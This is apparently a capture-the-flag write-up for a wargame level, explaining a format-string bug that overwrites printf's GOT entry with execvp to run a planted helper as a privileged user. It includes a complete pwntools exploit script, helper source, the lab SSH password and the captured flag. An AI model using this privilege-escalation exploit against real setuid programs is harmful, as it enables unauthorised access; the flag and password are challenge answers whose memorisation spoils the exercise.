# RainFall level04 — `riviera` (Format String → GOT = execvp)

- **Goal**: As `level04`, obtain `/home/flag04/.pass` (uid 1021).
- **Flag**: `x0w8xdgapz3tjopq2s11a27yro7krazm`
- **Vulnerability**: `printf(log_buf[idx].tag)` in `display_entry` — format string (arbitrary write via `%n`).
- **Technique**: overwrite printf@GOT with **execvp** → run a PATH-planted helper ELF as euid=flag04.
- **Key lesson**: why `system()` **fails** and why `execvp` **works**.

---

## 1. Protections & Addresses

| Protection | State | Impact |
| --- | --- | --- |
| PIE | None (0x400000) | GOT at a fixed address |
| RELRO | Partial | GOT writable → overwrite |
| NX | Enabled | No shellcode |
| CET | Binary supports / CPU lacks | Not enforced |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

```bash
nm -D libc.so.6 | grep -w execvp   # 0xef060   (note: the old write-up's 0xeefa0 was wrong)
nm -D libc.so.6 | grep -w system   # 0x058750
objdump -R riviera                 # printf@GOT = 0x404010
```
printf current value `0x7ffff7c60100`, system `..c58750`, execvp `..cef060`.

---

## 2. Vulnerability

```c
printf(log_buf[idx].tag);              // *** FORMAT STRING ***
// tag <= 31 bytes (fgets(tag,32)); printf(tag) is called TWICE
// (display_entry in handle_input + display_entry in flush_log) <- the key
```

**Arbitrary write**: put only format specifiers in `tag` (31B); put the **target address in `message`** (256B, read via `fgets` so NULs are preserved).
A PoC confirms `message[0:8]`=`%10$`, `message[8:16]`=`%11$`.

---

## 3. Why `system` fails and `execvp` works (core)

- `system("/bin/sh")` → internally runs `/bin/sh -c` = a **middle dash**.
- This environment's dash, when started in a setuid context (euid≠ruid), **drops both euid and saved-uid** (confirmed via `/proc/PID/status` showing `Uid: 1005 1005 1005 1005`). → even `-p` cannot recover (it's already dropped).
- **`execvp(file, argv)`** = find `file` in PATH and **execve** → replaces the current process (no dash). If the ELF is non-setuid, it **inherits the current euid (=1021)** → can read the flag.

> **The "tag = format string = filename" trick**: once GOT points at execvp, the 2nd `printf(tag)` becomes `execvp(tag, argv)`. `tag` has no `/`, so execvp searches PATH → place a **helper ELF named exactly `tag`** in PATH (`/home/level04`) and it runs.

> **gdb pitfall**: running a setuid binary under gdb makes the kernel disable setuid → the euid seen in gdb is fake. Always check **outside gdb via `/proc/PID/status`.**

---

## 4. Computing the GOT→execvp overwrite

```
execvp = ..cef060 → bytes 60 f0 ce f7    current = ..c60100 → 00 01 c6 f7
byte0:00→60, byte1:01→f0, byte2:c6→ce  (byte3=f7 unchanged)
```
Split into byte0 (`%hhn`) + bytes1:2 (`%hn`). Use **positional widths (`%1$Nc`)** — mixing plain `%Nc` with numbered specifiers corrupts glibc's arg indexing and smashes the stack.
> Hitting the exact `fgets(tag,32)` boundary (31B) breaks the final write → **keep it ≤30B.**

### Diagram — the two `printf(tag)` calls chain into a shell

There is no stack overflow here; the write is through `%n`. Two inputs run each
round: `tag` (the format string) and `message` (holds the target addresses).

```
  printf@GOT @ 0x404010 (fixed — No PIE)        message buffer (the %n targets)
  ┌──────────────────────────────┐             ┌──────────────────────────────────┐
  │ before:  &printf   (…c60100)  │             │ arg %10$ = p64(0x404010) → GOT     │
  │ after :  &execvp   (…cef060)  │ ◄───────────│ arg %11$ = p64(0x404011) → GOT+1   │
  └──────────────────────────────┘  %hhn / %hn  └──────────────────────────────────┘
        ▲ overwritten by the 1st printf(tag)
        │   tag = "%1$<b0>c%10$hhn%1$<w-b0>c%11$hn"   (≤30B, positional widths only)
        │
        └─ 2nd printf(tag)  ⇒  execvp(tag, …)  ⇒  PATH lookup runs the helper ELF
                                                   whose filename IS `tag`  (euid=flag04)
```

---

## 5. Exploit (self-contained)

Delivery is **pwntools + SSH**. pwntools resolves `execvp` from the VM's libc (`nm -D`),
uploads + compiles the helper on the VM, then runs `riviera` with `HOME` on `PATH`.

```python
from pwn import *
context.clear(arch='amd64', os='linux')

HOME, GOT, BASE = '/home/level04', 0x404010, 0x7ffff7c00000   # printf@GOT, libc base (ASLR off)
shell = ssh(host='localhost', user='level04', port=4242,
            password='8c33zqo7hytqnsx9h3nb4juf3rdjbd80')

# 1) resolve execvp from the VM's libc (note: strip the @@GLIBC suffix in nm output)
EXECVP = None
for line in shell.process(['nm','-D','/lib/x86_64-linux-gnu/libc.so.6']).recvall().split(b'\n'):
    f = line.split()
    if len(f) >= 3 and f[-1].split(b'@')[0] == b'execvp':
        EXECVP = BASE + int(f[0], 16); break
b0, w = EXECVP & 0xff, (EXECVP >> 8) & 0xffff

# 2) format string that overwrites the low 3 bytes of printf@GOT with execvp
TAG = ('%%1$%dc%%10$hhn%%1$%dc%%11$hn' % (b0, w - b0)).encode()

# 3) plant a helper named exactly `tag` on PATH (it cats the flag via raw syscalls)
helper_c = ('#include <fcntl.h>\n#include <unistd.h>\n'
            'int main(void){char b[256];int f=open("/home/flag04/.pass",O_RDONLY);'
            'if(f<0)return 1;ssize_t n;while((n=read(f,b,sizeof b))>0)'
            '{if(write(1,b,n)<0)return 1;}return 0;}\n')
shell.upload_data(helper_c.encode(), '/tmp/h.c')
shell.process(['gcc','-O2','-o', HOME+'/'+TAG.decode(), '/tmp/h.c']).recvall()

# 4) run riviera; msg holds the two GOT target addresses (positional args 10/11)
io = shell.process(['/home/level04/riviera'], env={'PATH': HOME + ':/usr/bin:/bin'})
io.sendline(TAG)                      # tag  (format string)
io.sendline(p64(GOT) + p64(GOT + 1))  # message (positional %n targets)
print(io.recvall(timeout=5).decode(errors='replace'))
```

**The helper ELF must never use `system`/`sh`** — it reads via raw open+read syscalls (embedded above).

**Result:** `x0w8xdgapz3tjopq2s11a27yro7krazm`

---

## 6. Likely Q&A

- **Why GOT overwrite (not ROP)?** → The bug is a format string, not a stack BOF → `%n` arbitrary write is the natural path.
- **Why does system fail?** → The `/bin/sh -c` middle dash drops both euid and saved-uid → not even `-p` recovers.
- **Why execvp?** → execve replaces the process without a dash → euid=flag04 is kept.
- **Measuring euid?** → gdb disables setuid → check outside gdb via `/proc/PID/status`.

## References
- dash privilege drop: https://blog.cmpxchg8b.com/2013/08/security-debianisms.html
- `execvp(3)`: https://man7.org/linux/man-pages/man3/exec.3.html
- Format strings: https://axcheron.github.io/exploit-101-format-strings/

> **Fact-check**: `execvp=0xef060`, `system=0x058750`, printf GOT `0x404010`, flag04 uid 1021 — measured on this machine (ASLR off, glibc 2.39). Re-measure elsewhere with `nm -D`/`objdump -R`/`/proc/PID/status`.
